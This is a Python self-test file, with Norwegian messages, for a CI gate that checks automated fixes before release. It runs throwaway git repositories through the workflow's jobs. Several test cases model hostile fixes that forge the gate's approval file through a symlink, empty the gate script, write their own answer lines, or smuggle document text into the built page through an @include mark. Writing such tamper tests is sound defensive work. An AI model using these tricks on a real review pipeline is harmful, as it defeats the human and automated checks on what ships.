            out.append((what + ': svaret er ikke 0 (%s)' % (koder[-1] if koder else 'ingen'), bool(koder) and koder[-1] != '0'))
            if fiendtlig: out.append((what + ': rettingen er stoppet (1), ikke «venter på klikk» og ikke uten svar (%s)' % (koder[-1] if koder else 'ingen'), koder[-1:] == ['1']))
            try: Rj = json.load(open(os.path.join(w, 'gate.json'), encoding='utf-8'))
            except (OSError, ValueError): Rj = None
            out.append((what + ': det som ligger igjen som portens svar, er ikke et bevis for et ja', not bevis(Rj, sha, '77') and not (isinstance(Rj, dict) and Rj.get('ok') is True)))
        except Exception as ex: out.append(('%s: prøven kunne ikke kjøres (%s)' % (what, str(getattr(ex, 'stderr', '') or ex)[:200]), False))
        finally: shutil.rmtree(w, ignore_errors=True)
    en('A, lenken gate.txt og en forfalsket gate.json', 'gate.txt', True, False, False)
    en('B, lenken gate-k.txt og en endring bare Jonas slipper', 'gate-k.txt', False, True, False)
    en('C, et tomt portskript', '', False, False, True)
    en('D, en delfil som skriver sin egen svarlinje og velter skrivingen av svaret', '', False, False, False, True)
    return out


def _motmainprove(rot, bevis3d=False, tilfelle='', spill=None, kutt='', vil='', wf_bytt=None):
    """The trial of a fix alone on main, run as the workflow's jobs run it (steg 239; before that one step did it all): [(what,
    held)]. rot: the tree whose workflow and gate are tried. A small repository with a fix, the gate's files beside it as porten/,
    the build, the map packs and the tests played (Node, pip, tests/run.py), the gate itself and git real. In order: the fix laid
    on main and the plan made (what «mm-plan» does: pamain.py and --lag-plan), the step of «mm-tester» once for each part of the
    plan, the step of «mot-main», and then the decision as «slipp» takes it (--avgjor --rent from the folder «mot-main» wrote,
    read with --les). bevis3d: the fix has a test of its own that is in none of the lists (as a fix's new test is), red without
    the fix and green with it; the played tests/run.py writes down how it was called, and the call on the build that goes out
    must have --3d. tilfelle (with bevis3d): 'rod', that test is red with the fix; 'ikke_rod_for', it is green without the fix
    too. Then the fix is not let out: the same answers as before the trial was split.
    spill (round 12 of the check: «mm-rode» and «mm-igjen» were not run here): the fix also has an old test that covers it (trip2),
    and the played tests/run.py answers from this table, {'med:trip2': ['FEIL', 'OK'], 'uten:trip2': ['OK']}: with and without
    the fix, one answer for each time the test is run (the last one again after that; no entry is green). The step of «mm-rode»
    then picks the red tests from the parts' answers, and the step of «mm-igjen» runs each again on main and alone, as the
    workflow's jobs do, before the decision. kutt: what did not deliver: 'rode' («mm-rode» failed, so nothing was run again),
    'igjen' («mm-igjen» left no answer), 'maskin' (one machine of the tests left no artifact), 'base' (the part that runs the
    fix's own tests without the fix left none). vil: the answer «slipp» must read. wf_bytt: (old, new) put into the workflow's
    text first, to see a case red against a fault made on purpose."""
    wf = open(os.path.join(rot, '.github', 'workflows', 'autofix.yml'), encoding='utf-8').read()
    if wf_bytt: assert wf_bytt[0] in wf; wf = wf.replace(wf_bytt[0], wf_bytt[1])
    if spill is not None: bevis3d = True
    w = tempfile.mkdtemp(prefix='gate-motmain-'); tmp = tempfile.mkdtemp(prefix='gate-motmain-tmp-')
    try:
        g = lambda *a: subprocess.run(['git', '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false'] + list(a), cwd=w, capture_output=True, text=True, check=True).stdout.strip()
        g('init', '-q')
        spilt_run = ("import os, sys\nR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))\nns = [a for a in sys.argv[2:] if not a.startswith('--')]\n"
                     "open(os.path.join(os.environ['RUNNER_TEMP'], 'kall.txt'), 'a').write(' '.join(sys.argv[1:]) + ' | ' + os.environ.get('KYST_DIST', '') + chr(10))\n"
                     "f = os.path.join(R, 'src', 'js', 'ui', 'fikset.js'); t = os.path.join(R, 'tests', 'ny3dprove.py')\n"
                     "ok = (os.path.exists(f) and 'ROD' not in open(f).read()) or (os.path.exists(t) and 'ALLTID' in open(t).read() and not os.path.exists(f))\n"
                     "for n in ns: print('%s %-14s 1 s  x' % ('OK  ' if ok or n == 'boottest' else 'FEIL', n))\nprint(' %d OK, 0 FEIL' % len(ns))\n")
        if spill is not None:
            spilt_run = ("import os, sys, json\nR = os.path.dirname(os.path.dirname(os.path.abspath(__file__))); T = os.environ['RUNNER_TEMP']\nns = [a for a in sys.argv[2:] if not a.startswith('--')]\n"
                         "sp = json.load(open(os.path.join(T, 'spill.json'))); tf = os.path.join(T, 'tell.json'); tell = json.load(open(tf)) if os.path.exists(tf) else {}\n"
                         "med = os.path.exists(os.path.join(R, 'src', 'js', 'ui', 'fikset.js'))\n"
                         "for n in ns:\n    k = ('med:' if med else 'uten:') + n; i = tell.get(k, 0); tell[k] = i + 1; q = sp.get(k) or ['OK']; r = q[min(i, len(q) - 1)]\n"
                         "    print('%s %-14s 1 s  x' % ('OK  ' if r == 'OK' else 'FEIL', n))\njson.dump(tell, open(tf, 'w')); print(' %d OK, 0 FEIL' % len(ns))\n")
            json.dump(dict({'uten:ny3dprove': ['FEIL']}, **spill), open(os.path.join(tmp, 'spill.json'), 'w'))
            os.makedirs(os.path.join(w, 'tests'), exist_ok=True); open(os.path.join(w, 'tests', 'trip2.py'), 'w').write('print(1)\n')
        for f, txt in (('src/styles.css', 'a{}\n'), ('tests/run.py', spilt_run if bevis3d else "print('OK   boottest       1 s  x'); print(' 1 OK, 0 FEIL')\n"), ('tests/unit/run.mjs', '\n'),
                       ('tools/map/game.py', "print('{\"kinds\": {\"chart\": [1], \"dtm\": [1]}}')\n"), ('tools/map/out/game/manifest.json', '{}\n'), ('build.mjs', '\n')):
            os.makedirs(os.path.dirname(os.path.join(w, f)), exist_ok=True); open(os.path.join(w, f), 'w').write(txt)
        g('add', '-A', '-f'); g('commit', '-q', '-m', 'main'); main = g('rev-parse', 'HEAD'); g('checkout', '-q', '-b', 'fiks')
        open(os.path.join(w, 'src', 'styles.css'), 'a').write('b{}\n')
        if bevis3d:
            os.makedirs(os.path.join(w, 'src', 'js', 'ui')); open(os.path.join(w, 'src', 'js', 'ui', 'fikset.js'), 'w').write('var fikset = 1; // %s\n' % ('ROD' if tilfelle == 'rod' else 'ok'))
            open(os.path.join(w, 'tests', 'ny3dprove.py'), 'w').write('print(1)  # %s\n' % ('ALLTID' if tilfelle == 'ikke_rod_for' else 'x'))
        g('add', '-A'); g('commit', '-q', '-m', 'fiks'); sha = g('rev-parse', 'HEAD')
        for f in ('tools/autofix/gate.py', 'tools/autofix/codexdom.py', 'tools/regresjon/deler.py', 'tests/run.py', 'docs/spill-faq.md', 'tools/release/pamain.py', 'tools/release/patchplukk.py'):
            if not os.path.exists(os.path.join(rot, f)): continue   # (a tree from before steg 239 has no pamain.py)
            os.makedirs(os.path.dirname(os.path.join(w, 'porten', f)), exist_ok=True); shutil.copy(os.path.join(rot, f), os.path.join(w, 'porten', f))
        for f in glob.glob(os.path.join(rot, 'tools', 'regresjon', '*.json')) + glob.glob(os.path.join(rot, 'tools', 'ci', '*.json')) + glob.glob(os.path.join(rot, 'tools', 'ci', '*.py')):
            os.makedirs(os.path.dirname(os.path.join(w, 'porten', os.path.relpath(f, rot))), exist_ok=True); shutil.copy(f, os.path.join(w, 'porten', os.path.relpath(f, rot)))
        os.makedirs(os.path.join(w, 'svar')); open(os.path.join(w, 'svar', 'gate.json'), 'w').write('{}')
        b = os.path.join(tmp, 'bin'); os.makedirs(b); ekte = shutil.which('git')
        for navn, body in (('git', 'for a in "$@"; do if [ "$a" = fetch ]; then exit 0; fi; done\nexec %s "$@"' % ekte), ('pip', 'exit 0'),
                           ('node', 'echo "dist/map/: 1 packs (the whole coast, tools/map/out/game)"; mkdir -p dist-pwa; echo "{}" > dist-pwa/version.json')):
            open(os.path.join(b, navn), 'w').write('#!/bin/sh\n%s\n' % body); os.chmod(os.path.join(b, navn), 0o755)
        e = dict(os.environ, PATH=b + os.pathsep + os.environ.get('PATH', ''), PR='1', SLIPP_SHA=sha, MAIN=main, GITHUB_RUN_ID='77', GITHUB_REPOSITORY='x/y', RUNNER_TEMP=tmp, AUTO_FIX_MIDDELS='')
        kjor = lambda sc, **env: subprocess.run([shutil.which('bash') or 'bash', '-e', '-c', sc], cwd=w, env=dict(e, **env), capture_output=True, text=True)
        port = os.path.join(w, 'porten', 'tools', 'autofix', 'gate.py'); ut = ''; tre = ''
        if 'mm-plan' in wf_jobber(wf):   # the plan and the parts, as «mm-plan» and «mm-tester» do it
            pm = subprocess.run([sys.executable, os.path.join(w, 'porten', 'tools', 'release', 'pamain.py'), sha, main, '--pr', '1', '--dir', w], capture_output=True, text=True, env=e)
            tre = (re.findall(r'(?m)^TRE ([0-9a-f]{40})$', pm.stdout) or [''])[-1]
            pl = subprocess.run([sys.executable, port, '--lag-plan', '--repo', w, '--base', main, '--kontroll', os.path.join(w, 'svar', 'gate.json'), '--out', os.path.join(tmp, 'plan.json')], capture_output=True, text=True, env=e)
            shutil.copy(os.path.join(tmp, 'plan.json'), os.path.join(w, 'plan.json'))
            for d in json.load(open(os.path.join(tmp, 'plan.json')))['deler']:
                p = kjor(wf_steg(wf, 'Mot main: testene (${{ matrix.del.navn }})'), NAVN=d['navn'], TESTER=d['tester'], ER_BASE=d['base'], TRE=tre); ut += p.stdout[-200:] + p.stderr[-200:]
                os.makedirs(os.path.join(w, 'art', 'mmdel-' + d['navn']), exist_ok=True)
                for f in glob.glob(os.path.join(w, 'del-*.json')): shutil.move(f, os.path.join(w, 'art', 'mmdel-' + d['navn'], os.path.basename(f)))
            if spill is not None:
                deler = json.load(open(os.path.join(tmp, 'plan.json')))['deler']
                if kutt in ('maskin', 'base'):   # (the artifact of one machine never came: the first part that is, or is not, the base part)
                    shutil.rmtree(os.path.join(w, 'art', 'mmdel-' + next(d['navn'] for d in deler if (d['base'] == 'ja') == (kutt == 'base'))))
                # «mm-rode»: the red tests picked from the parts' answers, by the job's own script (the one with --rode)
                os.makedirs(os.path.join(w, 'planen'), exist_ok=True); shutil.copy(os.path.join(tmp, 'plan.json'), os.path.join(w, 'planen', 'plan.json'))
                rs = next(sc for _, sc in wf_skript(wf_jobber(wf)['mm-rode']) if 'rode.json' in sc); go = os.path.join(tmp, 'rode-ut')
                pr_ = kjor(rs, GITHUB_OUTPUT=go) if kutt != 'rode' else None
                utd = dict(l.split('=', 1) for l in open(go).read().split('\n') if '=' in l) if os.path.exists(go) else {}
                # «mm-igjen»: each of them on a machine of its own, with the step of the job
                if utd.get('any') == 'true' and kutt not in ('rode', 'igjen'):
                    for r in json.loads(utd['deler']):
                        pi = kjor(wf_steg(wf, 'Mot main: igjen (${{ matrix.del.test }})'), TEST=r['test'], TRE=tre); ut += pi.stdout[-200:] + pi.stderr[-200:]
                        os.makedirs(os.path.join(w, 'art', 'mmdel-' + r['navn']), exist_ok=True)
                        for f in glob.glob(os.path.join(w, 'del-*.json')): shutil.move(f, os.path.join(w, 'art', 'mmdel-' + r['navn'], os.path.basename(f)))
                ut += ' [røde: %s]' % utd.get('deler', 'ikke valgt')[:120]
        p = kjor(wf_steg(wf, 'Rettingen alene på main: bygget og testene'), TRE=tre)
        # (the parts' answers where «slipp» unpacks them, beside what «mot-main» wrote)
        for k, f in enumerate(sorted(glob.glob(os.path.join(w, 'art', '**', 'del-*.json'), recursive=True))):
            os.makedirs(os.path.join(tmp, 'mm', 'deler', str(k)), exist_ok=True); shutil.copy(f, os.path.join(tmp, 'mm', 'deler', str(k), os.path.basename(f)))
        st = ''
        for f in (os.path.join(tmp, 'mm', 'status'), os.path.join(w, 'mm', 'status')):
            if os.path.exists(f): st = open(f).read().strip(); break
        # the decision as «slipp» takes it: its own reading of the fix, the answers from the folder «mot-main» wrote, read with --les
        sj = os.path.join(tmp, 'slipp.json')
        subprocess.run([sys.executable, port, '--avgjor', '--rent', '--repo', w, '--base', main, '--kontroll', os.path.join(w, 'svar', 'gate.json'), '--dir', os.path.join(tmp, 'mm'), '--out', sj], capture_output=True, text=True, env=e)
        les = subprocess.run([sys.executable, port, '--les', sj, '--sha', g('rev-parse', 'HEAD'), '--kjoring', '77'], capture_output=True, text=True, env=e).stdout.strip()
        hale = vask((ut + p.stdout + p.stderr)[-200:])
        if spill is not None: return [('avgjørelsen i «slipp» er %s (%s; %s)' % (vil, les, vask(ut[-260:])), les == vil)]
        if tilfelle:
            vil = {'rod': 'KODE 1', 'ikke_rod_for': 'KODE 3'}[tilfelle]
            return [('mot main, %s: avgjørelsen i «slipp» er %s (%s; bygget og bevisene: %s; %s)' % (tilfelle, vil, les, st, hale), les == vil and st == {'rod': 'testene', 'ikke_rod_for': 'ok'}[tilfelle])]
        if bevis3d:
            kf = os.path.join(tmp, 'kall.txt'); alle = open(kf).read().split('\n') if os.path.exists(kf) else []; kalt = [l for l in alle if l.endswith('| dist-pwa')]
            return [('«mot-main» med et bevis porten kjørte med 3D: delene, steget og avgjørelsen i «slipp» holder (%s; %s; %s)' % (st or 'ingen status', les, hale), p.returncode == 0 and st == 'ok' and les == 'KODE 0'),
                    ('beviset kjøres med --3d på bygget som skal ut, som i testjobbene (%s)' % '; '.join(kalt)[:200], any('ny3dprove' in l.split('|')[0] and '--3d' in l.split('|')[0].split() for l in kalt)),
                    ('testen ble kjørt av en del for seg, og på main uten rettingen av en annen (%d kall)' % len(alle), 'mm-plan' not in wf_jobber(wf) or sum(1 for l in alle if 'ny3dprove' in l and not l.endswith('| dist-pwa')) >= 2)]
        return [('steget i «mot-main» kommer gjennom porten, bygget og testene, og avgjørelsen i «slipp» er ja (%s; %s; %s)' % (st or 'ingen status', les, hale), p.returncode == 0 and st == 'ok' and les == 'KODE 0')]
    except Exception as ex: return [('prøven av «mot-main» kunne ikke kjøres (%s)' % vask(getattr(ex, 'stderr', '') or ex, 200), False)]
    finally: shutil.rmtree(w, ignore_errors=True); shutil.rmtree(tmp, ignore_errors=True)


def _merkeprove(linje, fil=None, tekst='', i='src/js/ui/01-i18n.js', etter=None, tekstsvar=False):
    """A fix that adds one line (linje) to a file of the game (i), and perhaps a new file (fil, tekst), in a small repository made
    here with real git: what the gate answers (check: 'STOPPET' a fault, 'VENTER' a risk for Jonas, 'UT' neither), and what the
    build's reader of the marks (tools/ci/byggmerke.mjs, the one build.mjs and the unit tests use) does with the fix's tree: 'FEIL'
    it stops, 'BYGGER' it builds, 'SMUGLET' it builds and the new file's text is in the page. The independent check of steg 238
    had «// se notatet: @include(../docs/x.md)» answered UT and built with the document's second line in the main script.
    etter: the line is laid in after the first line of i that has this text, not last. tekstsvar: the answer is (the gate's answer,
    whether the change is «only style and text», which needs no test seen red)."""
    global REPO
    d = tempfile.mkdtemp(prefix='gate-merke-'); gammel = REPO
    try:
        g = lambda *a: subprocess.run(['git', '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false'] + list(a), cwd=d, capture_output=True, text=True, check=True)
        def skriv(f, t, m='w'):
            os.makedirs(os.path.dirname(os.path.join(d, f)), exist_ok=True)
            with open(os.path.join(d, f), m + 'b') as o: o.write(t if isinstance(t, bytes) else t.encode('utf-8'))   # (bytes: no line break is translated on the way)
        g('init', '-q', '-b', 'arbeid')
        skriv('src/index.html', '<style>\n@include(styles.css)\n</style>\n<script>\n@include(js/ui/01-i18n.js)\n</script>\n'); skriv('src/styles.css', 'b{color:red}\n')
        skriv('src/js/ui/01-i18n.js', "const T = {\nno:{a:'b',\n c:'d'},\n};\nfunction t(k){ return T.no[k]; }\n")
        skriv('src/js/ui/phone/07-patch.js', "  const PATCH = [\n    ['gammel-011226', '01.12.2026', 'Tittel', 'Title', [\n       ['Linje.', 'Line.']]]];\n  function patch(){\n    const h = [];\n    if (S.test)\n      h.push('x');\n    return h;\n  }\n")
        skriv('src/data/mottak.json', '{"a": 1}\n'); skriv('docs/les.md', 'x\n')
        g('add', '-A'); g('commit', '-q', '-m', 'utgangspunktet'); g('checkout', '-q', '-b', 'fiks')
        if etter:
            ls = open(os.path.join(d, i), encoding='utf-8').read().split('\n'); k = next(n for n, l in enumerate(ls) if etter in l)
            skriv(i, '\n'.join(ls[:k + 1] + [linje] + ls[k + 1:]))
        else: skriv(i, linje + '\n', 'a')
        if fil: skriv(fil, tekst)
        g('add', '-A'); g('commit', '-q', '-m', 'rettingen')
        REPO = d; R = check('arbeid')
        port = 'STOPPET' if R['why'] else 'VENTER' if R['risk'] else 'UT'
        if tekstsvar: return port, bool(R['risiko'].get('css_tekst'))
        prog = ("import {utvid} from %s; let t; try { t = utvid(%s, 'index.html'); } catch (e) { console.log('FEIL'); process.exit(0); }"
                "console.log(%s && t.includes(%s) ? 'SMUGLET' : 'BYGGER');") % (json.dumps('file://' + os.path.join(ROOT, 'tools', 'ci', 'byggmerke.mjs')), json.dumps(os.path.join(d, 'src')),
                                                                              json.dumps(bool(tekst) and isinstance(tekst, str)), json.dumps((tekst.strip().split('\n') or [''])[-1] if isinstance(tekst, str) else ''))
        p = subprocess.run(['node', '--input-type=module', '-e', prog], capture_output=True, text=True, timeout=60)
        return port, p.stdout.strip() or 'node: ' + p.stderr.strip()[-200:]
    finally: REPO = gammel; shutil.rmtree(d, ignore_errors=True)



def wf_skript(tekst):
    """[(line, script)] of every run: of a workflow's text, as the runner gets it: a block (| or >) whole, and a run: on one line
    as YAML reads a plain value, ended at the first « #» (a quoted one, without its quotes). ${{ … }} is put in as «x»."""
    t = tekst.split('\n'); out = []
    for k, l in enumerate(t):
        m = re.match(r'^(\s*)(?:- )?run:\s*(.*)$', l)
        if not m: continue
        v = m.group(2).rstrip()
        if re.fullmatch(r'[|>][+-]?', v):
            ind = None; b = []
            for x in t[k + 1:]:
                if not x.strip(): b.append(''); continue
                i = len(x) - len(x.lstrip())
                if ind is None: ind = i
                if i < ind or i <= len(m.group(1)): break
                b.append(x[ind:])
            sc = '\n'.join(b).rstrip('\n')
            if v[0] == '>': sc = re.sub(r'(?<=\S)\n(?=\S)', ' ', sc)   # (folded: a single line break between two lines of text is a space)
        elif v[:1] in ('"', "'") and v.endswith(v[0]) and len(v) > 1: sc = v[1:-1].replace("''", "'") if v[0] == "'" else v[1:-1].replace('\\"', '"')
        else: sc = re.split(r'\s#', v, maxsplit=1)[0].rstrip()
        out.append((k + 1, re.sub(r'\$\{\{[^}]*\}\}', 'x', sc) + '\n'))
    return out



def _byggprove(**filer):
    """A small src/ made here (a template with a stylesheet, a picture and a script with a JSON value), with the files given laid
    over it (name with «/» written «__» and «.» written «_»: styles_css='…'; bytes or text), put together by the build's own
    reader (tools/ci/byggmerke.mjs side, the one build.mjs uses): 'BYGGER', or 'FEIL' when the build stops. The build is the
    wall (round 2 of the check of PR #571): whatever the gate read or did not read of a fix's lines, the page gets no script or
    style element the template does not have, and no source with a line break that hides what follows it."""
    d = tempfile.mkdtemp(prefix='gate-bygg-')
    try:
        alt = {'index.html': '<meta charset="utf-8">\n<style>\n@include(styles.css)\n</style>\n<body><b>@include(brand/logo.svg)</b>\n<script>\nconst D = 1;\n@include(js/a.js)\n</script>\n</body>\n',
               'styles.css': 'b{color:red}\n', 'js/a.js': "const A = /*@include(data/a.json)*/null, T = /*@text(data/a.json)*/null, B = '@include(data/b.b64)';\n", 'data/a.json': '{"a": 1}\n',
               'data/b.b64': 'QUJD\n', 'brand/logo.svg': '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><title>x</title><path d="M0 0"/></svg>\n'}
        navn = {k.replace('/', '__').replace('.', '_'): k for k in alt}
        for k, v in filer.items(): alt[navn[k]] = v
        for f, t in alt.items():
            os.makedirs(os.path.dirname(os.path.join(d, 'src', f)), exist_ok=True)
            with open(os.path.join(d, 'src', f), 'wb') as o: o.write(t if isinstance(t, bytes) else t.encode('utf-8'))
        prog = ("import * as m from %s; try { m.side(%s, 'index.html', {skript:1, stil:1}); console.log('BYGGER'); } catch (e) { console.log('FEIL'); }"
                % (json.dumps('file://' + os.path.join(ROOT, 'tools', 'ci', 'byggmerke.mjs')), json.dumps(os.path.join(d, 'src'))))
        p = subprocess.run(['node', '--input-type=module', '-e', prog], capture_output=True, text=True, timeout=60)
        return p.stdout.strip() or 'node: ' + p.stderr.strip()[-200:]
    finally: shutil.rmtree(d, ignore_errors=True)


def wf_ulest(tekst):
    """How many run: of a workflow's text wf_skript does not read as YAML does (the second check of PR #571): a key written
    another way ({run: …}, "run":, «run :»), a value on the next line, an indentation mark (|2) or a comment after the block's
    sign. None is in use; one that comes is counted here, and the selftest is red until this reader knows it."""
    n = 0
    for l in tekst.split('\n'):
        if re.match(r'^\s*#', l): continue
        m = re.match(r'^\s*(?:- )?run:(.*)$', l)
        if m:
            v = m.group(1).strip()
            if not v or (v[0] in '|>' and not re.fullmatch(r'[|>][+-]?', v)): n += 1
        elif re.search(r'(?:^\s*(?:- )?|[{,]\s*)["\']?run["\']?\s*:', l): n += 1
    return n


def wf_tillit(wf):
    """Why the workflow's jobs trust the fix's code further than they may (steg 231), a list, empty when none does: a job that runs
    code of the tree under test has no right to write, no secret, and every checkout of it leaves no credentials on the disk; a
    job that can write or has a secret runs no such code and never checks out the PR's commit; and the top of the file gives no
    rights to all jobs."""
    out = []
    if not re.search(r'(?m)^permissions: \{\}\s*$', wf): out.append('toppen av fila gir rettigheter til alle jobbene (skal være permissions: {})')
    for navn, t in wf_jobber(wf).items():
        kode = [what for rx, what in WF_KODE if rx.search(t)]; skriv = [what for rx, what in WF_SKRIV if rx.search(t)]
        if 'permissions:' not in t: out.append('%s: jobben sier ikke selv hvilke rettigheter den har' % navn)
        if kode and skriv: out.append('%s: kjører rettingens kode (%s) og har %s' % (navn, ', '.join(kode), ' og '.join(skriv)))
        if kode and t.count('actions/checkout@') != t.count('persist-credentials: false'): out.append('%s: kjører rettingens kode, og en checkout lar nøkkelen ligge på disken' % navn)
        # (python3 -c looks for what it imports in the folder the job stands in first; -I leaves that folder out)
        if not kode and re.search(r'python3?\s+-c\b', t): out.append('%s: python3 -c uten -I, så en fil i mappa jobben står i kan lastes i stedet for et bibliotek' % navn)
        # (what another job wrote is unpacked into a folder of its own, never over the job's tree, the gate's files or .git)
        if skriv and any('path:' not in b.split('\n      - ')[0] for b in t.split('actions/download-artifact@')[1:]):
            out.append('%s: kan skrive eller har en hemmelighet, og pakker ut en artefakt rett i arbeidsmappa (uten path)' % navn)
        # (the coordinator's check: a job that decides or can write never stands in a tree the fix has filled. Every checkout there
        # goes to a folder of its own, but for the working branch's own tree, and nothing is written into such a folder)
        if not kode:
            for b in t.split('actions/checkout@')[1:]:
                b = b.split('\n      - ')[0]
                if 'path:' not in b and 'ref: ${{ needs.plan.outputs.base }}' not in b: out.append('%s: sjekker ut et tre i roten av arbeidsmappa, der jobben skriver filene sine' % navn)
            m = re.search(r'(?:>>?|\btee(?:\s+-a)?|--out|\bcp\s+\S+)\s+"?(?:\./)?(?:pr|tre)/\S*', t)
            if m: out.append('%s: skriver inn i treet rettingen har fylt (%s)' % (navn, m.group(0)[:50]))
        if skriv and 'needs.plan.outputs.sha' in ''.join(re.findall(r'actions/checkout@[^\n]*\n(?:\s+(?:with:|[a-z-]+: [^\n]*)\n)*', t)):
            out.append('%s: kan skrive eller har en hemmelighet, og sjekker ut PR-ens commit' % navn)
    return out


def selftest():
    bad, n = [], [0]
    def case(what, names, own, mine, base_known, pr_again, base_more, unit_ok=(True, ''), unit_base=None, unit_own=False, css=False,
             want_why=None, want_risk=None, want_proof=None, want_base_runs=None, want_pr_runs=None):
        R = {'why': [], 'risk': [], 'risiko': {'klasse': risiko.LAV, 'css_tekst': css},
             'tests': {'names': names, 'own_names': own, 'own': ['tests/%s.py' % n for n in own], 'unit_own': unit_own}}
        n[0] += 1; runs = {'pr': [], 'base': []}; pr_again0 = {k: list(v) for k, v in pr_again.items()}
        def rp(ns): runs['pr'] += ns; return {n: (pr_again[n].pop(0) if pr_again.get(n) else 'FEIL') for n in ns}
        def rb(ns): runs['base'] += ns; return {n: base_more.get(n, 'OK') for n in ns}
        decide(R, mine, base_known, rp, rb, unit_ok, unit_base, cost=lambda n: {'tung': 1500}.get(n, 10))
        # the workflow: each red test on a machine of its own first (igjen_one with the same runs), then the decision replays them and
        # runs nothing itself; its answer must be the same
        R2 = {'why': [], 'risk': [], 'risiko': dict(R['risiko']), 'tests': {'names': names, 'own_names': own, 'own': ['tests/%s.py' % n for n in own], 'unit_own': unit_own}}
        pa = {k: list(v) for k, v in pr_again0.items()}
        fp = lambda ns: {m: (pa[m].pop(0) if pa.get(m) else 'FEIL') for m in ns}
        fb = lambda ns: {m: base_more.get(m, 'OK') for m in ns}
        pre = {m: igjen_one(m, m in own, base_known.get(m), fp, fb) for m in reds_of(R2, mine)}
        q = {m: list(d['retry']) for m, d in pre.items()}
        def rp2(ns): return {m: q[m].pop(0) for m in ns}   # (KeyError or IndexError: the decision asked for a run the machines had not done)
        def rb2(ns): return {m: pre[m]['base'] for m in ns}
        try: decide(R2, mine, base_known, rp2, rb2, unit_ok, unit_base, cost=lambda n: {'tung': 1500}.get(n, 10))
        except (KeyError, IndexError) as e: bad.append('%s: avgjørelsen ba om en kjøring maskinene ikke hadde gjort (%r)' % (what, e)); R2 = None
        if R2 and (R2['why'], R2['risk'], R2['tests']['bevis']) != (R['why'], R['risk'], R['tests']['bevis']):
            bad.append('%s: avgjørelsen fra egne maskiner (%r) er ikke den samme som i ett kall (%r)' % (what, R2['why'] + R2['risk'], R['why'] + R['risk']))
        # steg 231: the same case through the two jobs of the workflow. forbered() runs what is missing (the made-up runs stand in
        # for the build, the tests and the working branch's tree) and writes it as a part's file; avgjor_rent() decides from the
        # files alone, with every way to build or run anything cut, and must answer as the one call does. Once as the workflow
        # does it on a PR (the parts' answers are there, alt False), once as on main (nothing is, alt True)
        for alt in (False, True):
            if alt and not set(base_known) <= set(own): continue   # (on main only the fix's own tests are run on the base beforehand)
            got2 = _to_jobber(names, own, mine, base_known, pr_again0, base_more, unit_ok, unit_base, unit_own, css, alt)
            if got2 != (R['why'], R['risk'], R['tests']['bevis']):
                bad.append('%s: avgjørelsen uten rettingens kode (alt=%s) %r er ikke den samme som i ett kall %r' % (what, alt, got2, (R['why'], R['risk'], R['tests']['bevis'])))
        got = {'why': len(R['why']), 'risk': len(R['risk']), 'proof': R['tests']['bevis'], 'base_runs': runs['base'], 'pr_runs': runs['pr']}
        for k, w in (('why', want_why), ('risk', want_risk), ('proof', want_proof), ('base_runs', want_base_runs), ('pr_runs', want_pr_runs)):
            if w is not None and got[k] != w: bad.append('%s: %s er %r, skal være %r (%s)' % (what, k, got[k], w, '; '.join(R['why'] + R['risk'])))
    # all green with the fix's own test red before: out, and the old tests never ran on the working branch
    case('alt grønt', ['a', 'b', 'ny'], ['ny'], {'a': 'OK', 'b': 'OK', 'ny': 'OK'}, {'ny': 'FEIL'}, {}, {},
         want_why=0, want_risk=0, want_proof=['ny'], want_base_runs=[], want_pr_runs=[])
    # an old test red on the PR and red on the working branch: not the fix's, and not run again on the PR
    case('rød fra før', ['a', 'ny'], ['ny'], {'a': 'FEIL', 'ny': 'OK'}, {'ny': 'FEIL'}, {}, {'a': 'FEIL'},
         want_why=0, want_risk=0, want_proof=['ny'], want_base_runs=['a'], want_pr_runs=[])
    # an old test red on the PR, green on the working branch, red twice more: a fault
    case('ny feil', ['a', 'ny'], ['ny'], {'a': 'FEIL', 'ny': 'OK'}, {'ny': 'FEIL'}, {'a': ['FEIL', 'FEIL']}, {'a': 'OK'},
         want_why=1, want_base_runs=['a'], want_pr_runs=['a', 'a'])
    # red once, green alone: a test that is not steady, the fix goes on
    case('ustabil', ['a', 'ny'], ['ny'], {'a': 'FEIL', 'ny': 'OK'}, {'ny': 'FEIL'}, {'a': ['OK']}, {'a': 'OK'},
         want_why=0, want_risk=0, want_proof=['ny'], want_pr_runs=['a'])
    # no own test red before: only proof from an old test that is red on the working branch does not count (20.11.2026)
    case('ingen egen rød test', ['a', 'ny'], ['ny'], {'a': 'OK', 'ny': 'OK'}, {'ny': 'OK'}, {}, {},
         want_why=0, want_risk=1, want_proof=[])
    case('bevis bare fra egen test', ['gammel'], [], {'gammel': 'OK'}, {'gammel': 'FEIL'}, {}, {},
         want_why=0, want_risk=1, want_proof=[])
    # ... but a pure CSS or text change goes out without one
    case('ren CSS', ['a'], [], {'a': 'OK'}, {}, {}, {}, css=True, want_why=0, want_risk=0, want_proof=[])
    # the fix's own test red with the fix: a fault (before 20.11.2026 it was «red on both» and only waited for Jonas)
    case('egen test rød', ['ny'], ['ny'], {'ny': 'FEIL'}, {'ny': 'FEIL'}, {'ny': ['FEIL', 'FEIL']}, {},
         want_why=1, want_base_runs=[], want_pr_runs=['ny', 'ny'])
    # two new faults: the cheapest is tried first, and the gate stops there without trying the heavy one
    case('stopper ved første', ['tung', 'lett', 'ny'], ['ny'], {'tung': 'FEIL', 'lett': 'FEIL', 'ny': 'OK'}, {'ny': 'FEIL'},
         {'lett': ['FEIL', 'FEIL']}, {'lett': 'OK', 'tung': 'OK'}, want_why=1, want_base_runs=['lett'], want_pr_runs=['lett', 'lett'])
    # the unit tests red: a fault, and the red tests are not tried again at all
    case('enhetstester røde', ['a'], [], {'a': 'FEIL'}, {}, {}, {}, unit_ok=(False, '1 FEIL'), want_why=1, want_base_runs=[], want_pr_runs=[])
    # a test that gave no answer (a part that did not finish): a fault
    case('uten svar', ['a', 'b'], [], {'a': 'OK'}, {}, {}, {}, want_why=1)
    # the fix's own unit test red on the working branch and green with it is the proof
    case('egen enhetstest', ['a'], [], {'a': 'OK'}, {}, {}, {}, unit_base=False, unit_own=True, want_why=0, want_risk=0, want_proof=['unit'])
    # the size: the file list of PR #523 (the branch fiks/2026-12-11-t1047, 11.12.2026): two screenshots under docs/pr/<a branch with a
    # slash>/, three lines of code, two of patch notes and a new unit test. Before G2 each screenshot counted as 1998 lines (4032 in all)
    n[0] += 1
